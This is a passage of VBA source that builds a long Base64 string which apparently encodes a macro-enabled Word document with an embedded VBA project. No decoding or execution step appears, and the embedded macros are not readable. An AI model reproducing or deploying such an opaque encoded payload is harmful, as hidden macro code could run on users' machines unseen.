    sBase64 = sBase64 & "n5xHMWDEFlqMxt3S5Q/Ze58GJULgIonCcxmd51VgHaLg6/m3izhoICrA3wC/Yfa8"
    sBase64 = sBase64 & "uBHPRfi804gNBCiJSHKaEXsD1mUmTCkWHwWNj5TSsUj7M7Cx143/vQ9lWcipl16X"
    sBase64 = sBase64 & "N5PFcMdEloEUDTRCfmHl3/5gCBrfH3sYNcNQqe7/VZ8esDPB/6QLf++DD4S+ury/"
    sBase64 = sBase64 & "f4b8Oc/Iv61gs1rANjnBenaA9Vr3n5/2V5/Uf6J+NcGn/8mfL9f/X//AzGKwK/hE"
    sBase64 = sBase64 & "tn+0/jj4DkT7/z/x+WfkH/swrz8ZZgg+dJsjplksuyeOBFKVjRwZYknPRR4f8Zz9"
    sBase64 = sBase64 & "BZwloPpRbyoQvZA6VqNkNTX/ympU7I1Mqlo5JY6dEpZfOBjPXjtlDqtJJ0yVGOrR"
    sBase64 = sBase64 & "+b3CXHaqCPiF9ADY8RKhFVRXH5l5PeFmkZXzZDLtkbJSUxHoBN5BNBybyEyRuLR5"
    sBase64 = sBase64 & "xFJsyjPlOarJyihLnqyUF2pLectKTrAUh7xdJA9jZ8CjCfvl52AR0zbCbHNKiHzY"
    sBase64 = sBase64 & "ubOFuMMw1buHnFn3hZPvCjODTkt9A6msN5U5isrtpMFWZDaZ7UV77PXO8rDTZgs7"
    sBase64 = sBase64 & "ssrCCstOZ3h/b9BF1lFJ36+sc/jXrfP7eOUC4ukO+kW/O0RoO9gpoWclaWloaHI4"
    sBase64 = sBase64 & "zVayckF7S3F9c7Myb4du2wJqthab1LSla3AU+bRHgq7gAMA1Jol9ZSdDUoa4d85O"
    sBase64 = sBase64 & "HXqYYEwOUo3DGGo3j2SGU4Y6wo96ANzVh4+NdAMAXBep8EVWzcp6QWt5TZsdAdWj"
    sBase64 = sBase64 & "abQzZvsmVDLp0+0sozCezE29S59mV8+2Mzo7E30omMML3sP9E4jOJAj0l+eFxSrF"
    sBase64 = sBase64 & "OuECAO8P64MxkuoDaOrDQYOPTLXbvxtBiHQLFu/A+vub6mv0N5RVmOvLLWZrkbm+"
    sBase64 = sBase64 & "wlxUZq6yFNlL60uLKswN9Q74b7U7zVv0CZpYRTVX11qS3xh7XEKCBqFCjT4236LT"
    sBase64 = sBase64 & "Dc7EB/JKgb+AFaBGEyQBZMFoIhiPAHSkyyuUWmr0pVWlFosFioIMjgXzavRmi9nU"
    sBase64 = sBase64 & "YK40WU2VZVd/sTWt9hp9ZXllhdVqrrLZKuttdvkLx+Y5avQNlQ02s73eYXbg11Kq"
    sBase64 = sBase64 & "RxfhukawZtS5KQSWSAhSFOSqBM0XXTDX3FBaWWqpt5aZihwNVaYis9nRUFTpLCst"
    sBase64 = sBase64 & "MplsJkeV2Wwyldu2/MsSu/Nfru44lIyOq4iQGwq8WkA1FquR4tdcVlVqpKXlJiNN"
    sBase64 = sBase64 & "0Mh32CA3EmYz1iHiDUjQDKYpoqUOMO6JPMJsvBsr3/c6+3sJ2sk7+3Mxw/Oup/DS"
    sBase64 = sBase64 & "n8Q3lOD3Ij52OKYbQC+whDL46tB55AbwNvCfBb5loC8bSFE0xfSlLcdfpV39rwy8"
    sBase64 = sBase64 & "ki0kD36LoaQ88Eby4Ay4tEET45sVeuEvXG2ESh4QKAqYjishhx/S1sFf31eOLMCL"
    sBase64 = sBase64 & "WjpThK8bJisF36YPyghCjh7IsYTYwd+J/VZAvebonlPaqwevrhlasUSa+v1wphfK"
    sBase64 = sBase64 & "sMOvKJWN9YHfDb828JgCcBRTXVCTR2qP+CV9mvU10qqCb/l/S1qV0M4K+DX9Q9L6"
    sBase64 = sBase64 & "Opm0SK99xXQBcuAxP6Sv/FK6GWrDs9vBQ2wBu1gPtbaAbOxQ69eVuVSSC/jr0pnF"
    sBase64 = sBase64 & "0Dqspwt8YUHyYymc64F9bGOQDHxJTj+SXkj71VlV+hXp/FflZJFacbWclkILfJLR"
    sBase64 = sBase64 & "2SjJph3agXZIAKmVQv6V0l7UKEnnh2ALzInUc6c06v2QhvPvL2N+9cfwxYhbQGJg"
    sBase64 = sBase64 & "UuAvtsgBbS0H2TVACUUgIRN87bBlh+POL+aDDf7JPSiLplu+6EnlPzzi/53rA9cv"
    sBase64 = sBase64 & "GkgTlOG8aga0XHVl/L359M+MPwOaRUmmACBOBTidDt9M2M6C32z4ynBbRjP4VwYV"
    sBase64 = sBase64 & "V+Ocf/RzNTr6Osj1zlmo+W8avlQSfU2ytHZSBqNTBqOCjsDfPmdyMvWuaOH/B/D/"
    sBase64 = sBase64 & "//kPCvnv5/rf89k0yqiath9yHmU+D6UnZL+LaTgx8bcTfsPSzPklc44oGX4BbscT"
    sBase64 = sBase64 & "fjgTvGZCulyiQMgiwkT33YQMgeeLoInnAT70PLUWFwmW2G1/uoALBwCXzdbRm6Kb"
    sBase64 = sBase64 & "pRbV1uimtWzTVsy5wNV97Cg6z3CK9V/zolsVj+ehax5FX2ZNhrSuFeoBFH9nJy4p"
    sBase64 = sBase64 & "fQWfDTrR1b8assy5T0fiwvI6yWrnBpe3H3Jn/grLkZfI0/qxhlj2NeewgKsfuf77"
    sBase64 = sBase64 & "C3hciitzC8G5+7DdUijZljsxayweDaNJtph0JI3/2mfh9t8rlyIvjrx/B57qlZbK"
    sBase64 = sBase64 & "5HIVPbjMIW9jkIfxI8wRe74uFv5tN2JmKNwW8Mj5EE19507sibxf9PPoslw05gND"
    sBase64 = sBase64 & "zwRRPHwTFhULe8GiVimxqCglFbNISJzfgsgtmiIvVB2ZhUn1gugBpwJjRkSRXIfL"
    sBase64 = sBase64 & "TNIJcp6boLAUrPUrcN53310oja+m/m3876st05H0v0qV0b76V9iJNiHUH4ym/BX+"
    sBase64 = sBase64 & "92Fg29L5p2TRym4ZCrj4fZxfcOz9c4g5u7v7MHWwSkdSoUCQm+DrFnrkJUw8UgAI"
    sBase64 = sBase64 & "NgOzfd3BH0akNU4BpsdEPkpCosrLklh+RVrPlBf09k2JgV6Us5zhzx/hlO3B+DcY"
    sBase64 = sBase64 & "nqjX4FVJa5dtAi7DCT03ebFdAQyCwxg4fJhCNONdZiwxEF0vlUt84gfYhujDfHFo"
    sBase64 = sBase64 & "ux7DKrDaqxqmM+IwfunER6t1ZIqULxYuJyF4cW8pnh8IfJGCAP7H98QywzBfBeyn"
    sBase64 = sBase64 & "ilKL/ofwP8qp3RF9SdXShe1YjhQgh/FxKPvHN2A2b6DeFXKh/sG0uz+RRfqlOTqk"
    sBase64 = sBase64 & "wzkglScvbS413I2XFy7uy8VvmiGXHj2OJV0XwSQphC521ivr8aLti+6+5sBJCwPT"
    sBase64 = sBase64 & "vy6aYgv2ih/ci9P/i5IgaQmMvj8ofhZGoUmLn9Fj8lL4BQ5b/MUJcuKat7BrV729"
    sBase64 = sBase64 & "pGNxe9IuLEAaxmheeejWL8UJA32RJ9pLQWzWV58QObAE9QKG2nl6Xn1dmmGLfWtb"
    sBase64 = sBase64 & "+mGkMqRLCWehGPVj+WZUt0GPp+fbpdL9l8CGK6fxHD+6sjitcn6K8kPeojxi+Skw"
    sBase64 = sBase64 & "72I3RAQMj5Ou1bEfYq3tfoyLm3cct+VrdflpSfuJchjc1heiulC6K7f5dbyi2r2C"
    sBase64 = sBase64 & "EEj8A0pBioGLhcCJZx7AYcGwNkkEqBuLt8vZYqFtIQw1343CgjT5XWfRADeh5+Qh"
    sBase64 = sBase64 & "eX5IRkcKcPP3CJ/eoCNT/1Jme0CQAt1ihy/cEhUQvltFYkm8+TvsPpSCsW+wX7we"
    sBase64 = sBase64 & "ZR6j1cZYtbfHSTeVZBatzHZeA4OTGUuKju7Clo4orbbXixoyRvCU+Z2QAdkUv3kQ"
    sBase64 = sBase64 & "p1X0UJRwKR04NidqY+SotlhQm7RacRvKIHboLzrroRmSyo7FGLQt19yLGeUEOUxA"
    sBase64 = sBase64 & "jhL43mXUPRJBK8bPitKz4nPwDAxri0W1yUFtkYN4RqxnUuHR2Xvn96XL6er38dz+"
    sBase64 = sBase64 & "JxyLWFIs1O0nkoEPBTv+PwAAAP//AwBQSwMEFAAGAAgAAAAhANBVdpIsBwAADSIA"
    sBase64 = sBase64 & "ABUAAAB3b3JkL3RoZW1lL3RoZW1lMS54bWzsWluPGzUUfkfiP1jznmZmcq+aolwp"
    sBase64 = sBase64 & "7W672t0W8ehknBk3nvHIdnY3QkioPPGChASIB5B44wEhkEAC8cKPqdSKy4/A9kwm"
    sBase64 = sBase64 & "48RDKd2iCu1G2vjynePP5xwfn0xy442LmIAzxDimSd/xrrkOQMmcBjgJ+87902mt"
    sBase64 = sBase64 & "6wAuYBJAQhPUd9aIO2/cfP21G/C6iFCMgJRP+HXYdyIh0uv1Op/LYciv0RQlcm5B"
    sBase64 = sBase64 & "WQyF7LKwHjB4LvXGpO67brseQ5w4IIGxVHtvscBzBE6VSufmRvmEyH+J4GpgTtiJ"
    sBase64 = sBase64 & "Uo0MCY0Nlp5642s+IgycQdJ35DoBPT9FF8IBBHIhJ/qOq/+c+s0b9UKIiArZktxU"
    sBase64 = sBase64 & "/+VyuUCw9LUcC2eFoDvxu02v0K8BROzjJl31KvRpAJzP5U4zLmWs12q7XT/HlkBZ"
    sBase64 = sBase64 & "06K71/EaJr6kv7Gvv9ce+k0Dr0FZs7m/x2lvMm4ZeA3Kmq09/MD1h72GgdegrNne"
    sBase64 = sBase64 & "wzcng44/MfAaFBGcLPfR7U63287RBWRByS0rvNduu51xDt+i6qXoyuQTURVrMXxI"
    sBase64 = sBase64 & "2VQCtHOhwAkQ6xQt4FziBqmgHIwxTwlcOyCFCeVy2PU9TwZe0/WLl7Y4vI5gSTob"
    sBase64 = sBase64 & "mvO9IcUH8DnDqeg7t6VWpwR58vPPjx/9+PjRT48/+ODxo+/AAQ4jYZG7BZOwLPfH"
    sBase64 = sBase64 & "1x//+eX74Pcfvvrjk0/teF7GP/32w6e//Pp36oVB67Pvn/74/ZPPP/rtm08s8AGD"
    sBase64 = sBase64 & "szL8FMeIg7voHBzTWG7QsgCaseeTOI0gLksMkpDDBCoZC3oiIgN9dw0JtOCGyLTj"
    sBase64 = sBase64 & "AybThQ345uqhQfgkYiuBLcA7UWwADyklQ8qse7qj1ipbYZWE9sXZqow7hvDMtvZo"
    sBase64 = sBase64 & "x8uTVSrjHttUjiJk0Dwi0uUwRAkSQM3RJUIWsXcwNux6iOeMcroQ4B0MhhBbTXKK"
    sBase64 = sBase64 & "Z0Y0bYVu4Vj6ZW0jKP1t2ObwARhSYlM/RmcmUp4NSGwqETHM+CZcCRhbGcOYlJEH"
    sBase64 = sBase64 & "UEQ2kidrNjcMzoX0dIgIBZMAcW6TucfWBt07UOYtq9sPyTo2kUzgpQ15ACktI8d0"
    sBase64 = sBase64 & "OYpgnFo54yQqY9/iSxmiEBxRYSVBzROi+tIPMKl09wOMDHc/+2zfl2nIHiBqZsVs"
    sBase64 = sBase64 & "RwJR8zyuyQIim/IBi40UO2DYGh3DVWiE9gFCBJ7DACFw/y0bnqaGzbekb0cyq9xC"
    sBase64 = sBase64 & "Ntvchmasqn6CuKyVVHFjcSzmRsieoJBW8Dlc7ySeNUxiyKo0312aITOZMXkYbfFK"
    sBase64 = sBase64 & "5ksjlWKmDq2dxD0eG/ur1HoUQSOsVJ/b43XNDP/9kzMmZR7+Cxn03DIysf9j25xC"
    sBase64 = sBase64 & "YiywDZhTiMGBLd1KEcP9WxF1nLTYyiq3MA/t1g31naInxskzKqD/rvKR9cWTL760"
    sBase64 = sBase64 & "YC+n2rEDX6TOqUolu9VNFW63phlRFuBXv6QZw1VyhOQtYoFeVTRXFc3/vqKpOs9X"
    sBase64 = sBase64 & "dcxVHXNVx9hFXkIdsy1d9AOgzWMerSWufOazwISciDVBB1wXPVye/WAqB3VHCxWP"
    sBase64 = sBase64 & "mNJINvPlDFzIoG4DRsXbWEQnEUzlMp5eIeS56pCDlHJZOOlhq241QVbxIQ3yJ3iq"
    sBase64 = sBase64 & "wtJPNaUAFNtxt1WMyyJNZKPtzvYRaKFe90L9mHVDQMk+D4nSYiaJhoVEZzP4DBJ6"
    sBase64 = sBase64 & "Z5fComdh0VXqK1not9wr8nICUD0QbzUzRjLcZEgHyk+Z/Ma7l+7pKmOa2/Yt2+sp"
    sBase64 = sBase64 & "rpfjaYNEKdxMEqUwjOTlsTt8yb7ubV1q0FOm2KfR6b4MX6skspMbSGL2wLni1FF6"
    sBase64 = sBase64 & "5jDtOwv5iUk241Qq5CpVQRImfWcuckv/m9SSMi7GkEcZTE9lBoixQAwQHMtgL/uB"
    sBase64 = sBase64 & "JCVyPXloXlVyvnLCq0ZOv5W9jBYLNBcVI9uunMuUWGdfEKw6dCVJn0TBOZiRFTuG"
    sBase64 = sBase64 & "0lCtjqe8G2AuClcHmJWie2vFnXyVn0Xjy5/tGYUkjWB+pZSzeQbX7YJOaR+a6e6u"
    sBase64 = sBase64 & "zH6+mVmonPTC1+6zhdREKWtW3CDq2rQnkJd3y5dYbRO/wSrL3bvJrrdJdlXXxIvf"
    sBase64 = sBase64 & "CCVq28UMaoqxhdp21KR2iRVBabkiNKsuicu+DnajVt0Qm8JS9/a+16azhzLyx7Jc"
    sBase64 = sBase64 & "XZFshCSypymnR0xzn9FgnTcJz05JtqdNGiDJMVoAHFzIlGkzTv7FcZHEjrMF1OVV"
    sBase64 = sBase64 & "CFqtagrmeIXLDmwhnAX43woXEnplWXsXwrostykQF8XKGT5zWJE1ckupXLNnRfnZ"
    sBase64 = sBase64 & "j8HR5mvdLJ3q0U2KvhBgxXDfeddtDZojvzWqud3WpNZsNN1atzVo1AatVsObtDx3"
    sBase64 = sBase64 & "PPTfk/REFHutzIFTGGOyzn/7oMf3fv8Qbz6wXJvTuE71p4m6Fta/f/D86t8/SKtI"
    sBase64 = sBase64 & "Wv7Ea/oDf1Qbjb12remP27VupzGojfz22B/ITN6eDt5zwJkGe8PxeDpt+bX2SOKa"
    sBase64 = sBase64 & "7qBVGwwbo1q7Oxn6U2/SHLsSnDviIs/BuS02UXnzLwAAAP//AwBQSwMEFAAGAAgA"
    sBase64 = sBase64 & "AAAhAAgUYO+/AAAAFQEAAB4AAAB3b3JkL19yZWxzL3ZiYVByb2plY3QuYmluLnJl"
    sBase64 = sBase64 & "bHNszz1rAzEMBuC90P9gtPd06VBKOV+WUshaku6qrbszOVvGMvn49zF0aWhH6UUP"
    sBase64 = sBase64 & "r4btJa7mxEWDJAubrgfDyYkPabZw2H88vYLRSsnTKoktXFlhOz4+DJ+8Um1HuoSs"
    sBase64 = sBase64 & "pilJLSy15jdEdQtH0k4yp5ZMUiLVNpYZM7kjzYzPff+C5bcB451pdt5C2fkNmP01"
    sBase64 = sBase64 & "8x87BldEZaqdk4gyTcH9p+JZiv/6pneq1CQqM1cLp59F18oBjgPePTPeAAAA//8D"
    sBase64 = sBase64 & "AFBLAwQUAAYACAAAACEAbddtzqsCAADyCgAAEAAAAHdvcmQvdmJhRGF0YS54bWyk"
    sBase64 = sBase64 & "ltty2jAQhu8703fw+D6WDYEQBshkAm3pFJJpnAcQssBurMNIMoe3r+Rz6zZjmxsk"
    sBase64 = sBase64 & "bO+n37va35o9nElsHbGQEaNz23Nc28IUsSCih7n95n+5mdiWVJAGMGYUz+0LlvbD"
    sBase64 = sBase64 & "4vOn2Yni6XEHXxPOl1BBS3OonJ44mtuhUnwKgEQhJlA6JEKCSbZXDmIEsP0+Qhic"
    sBase64 = sBase64 & "mAjAwPXcdMYFQ1hKvegTpEco7RyHzu1ogYAnHWyAtwCFUCh8rhheZ8gI3INJEzTo"
    sBase64 = sBase64 & "AdJvOPCaqGFn1BgYVQ3QbS+QVtUgjfqR/vFy436kQZN01480bJIm/UiN7USaG5xx"
    sBase64 = sBase64 & "TPXNPRMEKv1XHACB4j3hNxrMoYp2URypi2a64wIDI/reQ5GOKglkGHQm3AHCAhwP"
    sBase64 = sBase64 & "g4LC5nYi6DSPvynjjfRpFp8PZQSO2y2rl7sH+KxiqYpY0SZ3WfiSoYRgqtKsAYFj"
    sBase64 = sBase64 & "nUdGZRjx0h1IX5q+GRaQ40cJOJK4eO7EvZat9j9rW2ZlqIBt5Oe1I3Gm/GOi57ao"
    sBase64 = sBase64 & "pkGUEW0k/LlmoYToHVwt3Cs1teR6Lc2nAAwagDHCLT8WBWOSMwCquttwopZtVXCy"
    sBase64 = sBase64 & "qhhOVCXWa+mBf4upAYKkE2IwLHSYwYTXWDJQQdgNV9QImFj9hQ+hLJsmI+5bGkFB"
    sBase64 = sBase64 & "vK0Rsw0WM1T6mWHibkkblcALqdWQH65r1K+CJbyiRdfR1pVln8wJqgMrb/i6Ccnr"
    sBase64 = sBase64 & "xLyGkGsnJ2i6PlAm4C7WinT7WroDrbQC5ldvZDOkU3xOr5v9k0/2sZkEiWUs0V6k"
    sBase64 = sBase64 & "J0GCAlnOrHSEWtYWEs33V5uXH4/+6uXn8/fVk+/439avy+ent81q6zubx/XWTiNo"
    sBase64 = sBase64 & "9jAmXHs9fhHsF0bK8cNIFu7tbFLTMQ/vVhSJC1dz23WzK4joso/GNljMQCUpndbO"
    sBase64 = sBase64 & "qYvfAAAA//8DAFBLAwQUAAYACAAAACEA8byqR70DAACgCwAAEQAAAHdvcmQvc2V0"
    sBase64 = sBase64 & "dGluZ3MueG1stFbbbts4EH1fYP/B0PM6uvjSVKhTxEm9aRFvF5WLPlMiZRHmRSAp"
    sBase64 = sBase64 & "O96v3yElWmpjFHGLvEijOTNnhsPhUO/eP3E22hOlqRSLIL6KghERhcRUbBfB181q"
    sBase64 = sBase64 & "fB2MtEECIyYFWQRHooP3N3/+8e6QamIMmOkRUAid8mIRVMbUaRjqoiIc6StZEwFg"
    sBase64 = sBase64 & "KRVHBj7VNuRI7Zp6XEheI0Nzyqg5hkkUzYOORi6CRom0oxhzWiipZWmsSyrLkhak"
    sBase64 = sBase64 & "e3kP9ZK4rcu9LBpOhHERQ0UY5CCFrmitPRv/VTYAK0+y/9ki9px5u0McvWC5B6nw"
    sBase64 = sBase64 & "yeMl6VmHWsmCaA0bxJlPkIo+8PQZ0Sn2FcTuluiowD2OnDTMfHYZQfKMYF6Qp8s4"
    sBase64 = sBase64 & "rjuOEDyHPBRfxjM/8dC+sPH815IZEODmIopk4vOwL+s+4NLY4OoyOr9HofVFBlVI"
    sBase64 = sBase64 & "nzqyZSzZZYzTAWPbYEwWuyEnuaxosxPhkfd7qJ+ndaarW+iR5gqpdmZ0Lc2L9ONW"
    sBase64 = sBase64 & "SIVyBulAa4+gO0cuO/uETbYvJ5Inp7e17YSSWQFKfwMjbU/JYQQvBAkJG5oFodVj"
    sBase64 = sBase64 & "UqKGmQ3KMyNrb/EmiVq4qJBChSEqq1EBJ+5OCqMk83ZY/iPNHUw8BQey83Dzr5ey"
    sBase64 = sBase64 & "dpaCh0AcFvHdfFxLDMPukDaKvrza1sFFj2fDkD8GkjD7FcVkY4uXmSMjK0g+o/+R"
    sBase64 = sBase64 & "W4E/NdpQYHRT8jcy+FkCRNjIn2G7N8earAgyDZTplYK5nVgxWq+pUlJ9FBjG96sF"
    sBase64 = sBase64 & "o2VJFASgyJA1tA9V8uDq/EAQhiv3leI2mnwDYzhtkw205W4pjZH84VhXUOvf20nX"
    sBase64 = sBase64 & "7+GwfeHHAWsvfJHSnEyjD7P4LrpvM7Voj0T30fUkOYfEt/Hb5fU5ZH47m9126/4e"
    sBase64 = sBase64 & "Wb5Jkg9vzyF9BuEpU57ai/pf5SXb7iPeetwhniuKRmt7lYfWIle7JRUezwnMIzJE"
    sBase64 = sBase64 & "sib34HjcAhqmBltB4T3gisZTTHV9T0onszVS2563s1BntTB7Pp24Cmgnov5Wsqlb"
    sBase64 = sBase64 & "9KBQ3baxN4mn086TCvNIudfrJs+8l4AJOoAagT/vlatTX55DaqAt3Dh4RK69nC0R"
    sBase64 = sBase64 & "469Z135MZbZ1yBrVdduB+TZeBIxuKxPbpjHwheGPz33k26TDEoclLeY+UGFXBtad"
    sBase64 = sBase64 & "0OsSrxvYTbxu0uumXjftdTOvm/W6udfNra6CmaMYFTs4DF60+lIyJg8EP/T4M5W/"
    sBase64 = sBase64 & "GgoKO54ded5P/KsWY1TD6azhcjBSeewvh8Uzd2sYd0Khdl9IuUSa4LZX/a/1zf8A"
    sBase64 = sBase64 & "AAD//wMAUEsDBBQABgAIAAAAIQDIyBbXGgYAAIkzAAAaAAAAd29yZC9nbG9zc2Fy"
    sBase64 = sBase64 & "eS9kb2N1bWVudC54bWzsW8ty2zYU3Xem/6DRItMuEAIg+IASOcMHmMkuEyfTNU1C"
    sBase64 = sBase64 & "Ehu+SlK2NG0/oF11mV2/o7/TL+gn9IIUJTlyE1mJZ2RVGxMgcA8u7j3nEqTt5y8W"
    sBase64 = sBase64 & "WTq4llWdFPl4SJ7i4UDmUREn+XQ8fPc2QPZwUDdhHodpkcvxcCnr4YuLb795fjOa"
    sBase64 = sBase64 & "pkVdh9XSL6J5JvNmAFB5Pbopo/Fw1jTlSNPqaCazsH6aJVFV1MWkeRoVmVZMJkkk"
    sBase64 = sBase64 & "tZuiijWKCW5bZVVEsq5hXS/Mr8N6uIKLFvuhxVV4A8YKkGnRLKwaudhgkHuDGBrX"
    sBase64 = sBase64 & "7F0gegAQ7JCSXSj93lCmprzaAWIHAYFXO0jGYUh3bM48DInuIlmHIem7SPZhSDt0"
    sBase64 = sBase64 & "ynYJXpQyh8FJUWVhA91qqmVh9X5eIgAuwya5StKkWQImNnuYMMnfH+ARWK0RMj2+"
    sBase64 = sBase64 & "N4KlZUUsUz3uUYrxcF7lo5U9Wtsr10ed/eqytpDpfsvCclyTiyatm9622id2nXlf"
    sBase64 = sBase64 & "WNqoaZVMIY5FXs+Scl0dskPRYHDWg1x/KgDXWdrPuynJnlL7r9Lmd2nYAO7j/ip3"
    sBase64 = sBase64 & "Wdp5/mlEgvfIpoJYW+zjwu01e08yYPBm4YNCsxVcsmfx6QHoDoAZyT0fFj2GvcLQ"
    sBase64 = sBase64 & "oo26FU6yp6x6nC4rCifZBJbsWQM/dmYLIJ7fC4LqvR/qosy3sOq4iWf3g+tzpCnb"
    sBase64 = sBase64 & "sAlnYb0WTYc42bMQ9IhsC7EjWFpE63qmMOX9gmasAZfZVg7L6ZcJ9WVVzMsNWvJl"
    sBase64 = sBase64 & "aK82JftGHaLugbUS/HYRqr/MmctZWEIlz6LRq2leVOFVCh6BfAegwEGbAfUTiKwu"
    sBase64 = sBase64 & "bVMu2vuKP6vGJFWNeD5QJXF4AYfBuIhew0Oy3mpvNV9XqpOHGWCPYhnBso0EjZEh"
    sBase64 = sBase64 & "9K9DINGz74eamhPBwLSollvz2/GXMpdVmHaTpmGaymrZj8VyEs7TRo1ptxGaZSlb"
    sBase64 = sBase64 & "l1Sjnx7Om0Isyg5qe6AupcJd4axtr+QsvE6K6lant4mKvIGHysrm1tTpXMWwm/az"
    sBase64 = sBase64 & "aVgmNzBFtu3biEFekCMIQYFj+0S3PIsb/q8rlFtBW3XcIm53VAIiHNbjN+Mhxo5u"
    sBase64 = sBase64 & "UoupGLa3/C4OaoQRFlDRj7zeutWCdNDlZbNM17t3ICxeUVUy6nezmtb9UG3gjJM2"
    sBase64 = sBase64 & "ssohxF638famNyuAcYM38qd5Usla0QlopFBgMIBkXYXR+xYlAKsaVgzrKAFRXUKm"
    sBase64 = sBase64 & "5ODdq4HIih8T5a4M68apk/CusZmT13caRfXOXbWDW4ur3q7z2mE7g72o6wiKjujE"
    sBase64 = sBase64 & "IUcTMLvDuXZMHSCB7YGJee9Zh7wToebinz8//Nbyb/8ddNna5k5Hl03/YFmiE9dl"
    sBase64 = sBase64 & "oGMbC4GR6RMOurQwsim2kKCeGXiGz4VvnXV51uWR6XKEvjttXVLfIlyYHBmCU8SI"
    sBase64 = sBase64 & "6SCOHY6I63KKA6JTJs66PG1dUlP/vCz//vDX8ajyxEVpcWIaum4gIYSHmCECZIMg"
    sBase64 = sBase64 & "kcst04EnJiaBdxblWZTHJUr0y2mr0uQWx9RzkeX5GLHA8RE3GUhTEO66TPhOEJxV"
    sBase64 = sBase64 & "efJHWII/K0s4wv5xPLo8cVl6IEJquBjxwPLhzdKEFgaBcse2A2w5vsDnN8uzLI9O"
    sBase64 = sBase64 & "lif+wcei1CO6b6LAUR98AttFnHkOMrHBmSWYT312luXpf/Bx9pHl78cjy1P/EMus"
    sBase64 = sBase64 & "wOfU9BDRHQMxhzJkU9dGxCI6J67DceCcdXnW5ZHp8knaPBs/mTbPTludgti2CByB"
    sBase64 = sBase64 & "dCF0BM9JilxKMLJdLJjhuC71jvowCzyEiR0Df0jyqfr7xrpVRku8AAf6yuoBuTL+"
    sBase64 = sBase64 & "HxCFBurboGUg33ZdxFwbXniALkgELjewTYjN9UdNFGE/PFHaojI+baKA4nxuMQdh"
    sBase64 = sBase64 & "IgLETJMBUTBDLjMNxxY+PPwfd0UR1sMTBaHTryg8YOpX8RYy9QAjRnUTuQKeP4bh"
    sBase64 = sBase64 & "UeLpTEBNedxE6b4QPHhFQei0icIcj1imbwM9HAZnFMdFNmECeZT5vqe7LqP8URPF"
    sBase64 = sBase64 & "D74qUbqEdDmqt928TKZwgp5X7QvKYXxRBHi7uIsvX+c4ym3sm4wgOFFATTA9gmzf"
    sBase64 = sBase64 & "tZBtBC4xbV3XyQN8xFlnqrmoW/run4xNu247H//vzMW/AAAA//8DAFBLAwQUAAYA"
    sBase64 = sBase64 & "CAAAACEAhwofpsQDAACwCwAAGgAAAHdvcmQvZ2xvc3Nhcnkvc2V0dGluZ3MueG1s"
    sBase64 = sBase64 & "tFbbbts4EH1fYP/B0PM6smRJDYw6RS71pkW8LSoX+0yJlEWYF4Gk7Lhfv0NKtNQm"
    sBase64 = sBase64 & "W8Qt8mJRc2bOjIaHQ79998jZZE+UplIsg+hiFkyIKCWmYrsMvm5W08tgog0SGDEp"
    sBase64 = sBase64 & "yDI4Eh28u/rzj7eHhSbGgJueAIXQC14ug9qYZhGGuqwJR/pCNkQAWEnFkYFXtQ05"
    sBase64 = sBase64 & "Uru2mZaSN8jQgjJqjmE8m2VBTyOXQavEoqeYcloqqWVlbMhCVhUtSf/wEeolebuQ"
    sBase64 = sBase64 & "O1m2nAjjMoaKMKhBCl3TRns2/qtsANaeZP+zj9hz5v0O0ewFn3uQCp8iXlKeDWiU"
    sBase64 = sBase64 & "LInWsEGc+QKpGBInT4hOuS8gd/+JjgrCo5lbjStPzyOInxBkJXk8j+Oy5wghcsxD"
    sBase64 = sBase64 & "8Xk82YmHDo2Nsl8rZkSA27Mo4rmvwz5s+IhLY4Pr8+j8HoU2FhlUI31SZMdYsfMY"
    sBase64 = sBase64 & "kxFjJzAmy92Yk5zXtPREeOTDHuqnZT2j6g56oIVCqpsZvaR5ufiwFVKhgkE5IO0J"
    sBase64 = sBase64 & "qHPiqrO/sMn24Zbk0dltb/tFxewCWn8FI21PyWECDwQFCZuaBaG1Y1KhlpkNKnIj"
    sBase64 = sBase64 & "G+/xJp51cFkjhUpDVN6gEk7crRRGSeb9sPxHmluYeAoOZB/h5p9dtZqs3j+go2zN"
    sBase64 = sBase64 & "CMm72QoMAnH4qO/m5VpiGH4QqujLu28DXDVROi7hx0QS7gJFMdnYZubmyMgKPian"
    sBase64 = sBase64 & "38i1wB9bbSgwuqn5GxX8rAAibOZPsP2bY0NWBJkW2vZKydzOrBht1lQpqT4IDOP8"
    sBase64 = sBase64 & "1ZLRqiIKElBkyBrkRJU8uD7fE4ThCn6lvKCwf8EZTt98AzLd3UhjJL8/NjX0+vd2"
    sBase64 = sBase64 & "0uk/HMsZ/khg7RdfpDQn11kSJav4fVepRQdkdje7nMfPIVGapbfPIv/Pll2n6XXf"
    sBase64 = sBase64 & "ke+R63kWv0n6mvtK+cJe3J+VX1m5T3gXcYt4oSiarO3VHlqPQu1uqPB4QWA+kTGS"
    sBase64 = sBase64 & "t4UHp9MO0DBF2Aoa7wHXNL7AVDd3pHJrtkZqO/D2HupZK8yijyeuEuRE1N9Ktk2H"
    sBase64 = sBase64 & "HhRqOhl7lyhJ+kgqzAPl3q7bIvdRAibqCGoF/rRXrk9Dew4LA7Jw4+ABOXk5XyKm"
    sBase64 = sBase64 & "X/NefkzlVjpkjZqmU2CxjZYBo9vaRFY0Bt4w/AN0L8U27rHYYXGHuRdU2i8D734x"
    sBase64 = sBase64 & "2GJvG/nNvW0+2BJvSwZb6m3pYMu8LbO2GmaOYlTs4DD4pbVXkjF5IPh+wJ+Y/FVR"
    sBase64 = sBase64 & "Utjx/MiL4Qa46DBGNZzOBi4LI5XH/nJYlLpbxLgTCr37QqobpAnutOr/al/9BwAA"
    sBase64 = sBase64 & "//8DAFBLAwQUAAYACAAAACEAg9C15eYAAACtAgAAJQAAAHdvcmQvZ2xvc3Nhcnkv"
    sBase64 = sBase64 & "X3JlbHMvZG9jdW1lbnQueG1sLnJlbHOskk1LxDAQhu+C/yHM3aa7iohsuhcR9qr1"
    sBase64 = sBase64 & "B2TT6Qemk5AZP/rvDcJqF5fFQ4/zDvO8TyCb7efo1TsmHgIZWBUlKCQXmoE6Ay/1"
    sBase64 = sBase64 & "49UdKBZLjfWB0MCEDNvq8mLzhN5KPuJ+iKwyhdhALxLvtWbX42i5CBEpb9qQRit5"
    sBase64 = sBase64 & "TJ2O1r3aDvW6LG91mjOgOmKqXWMg7ZprUPUU8T/s0LaDw4fg3kYkOVGhP3D/jCL5"
    sBase64 = sBase64 & "cZyxNnUoBmZhkYmgT4uslxThPxaH5JzCalEFmTzOBb7nc/U3S9a3gaS2e4+/Bj/R"
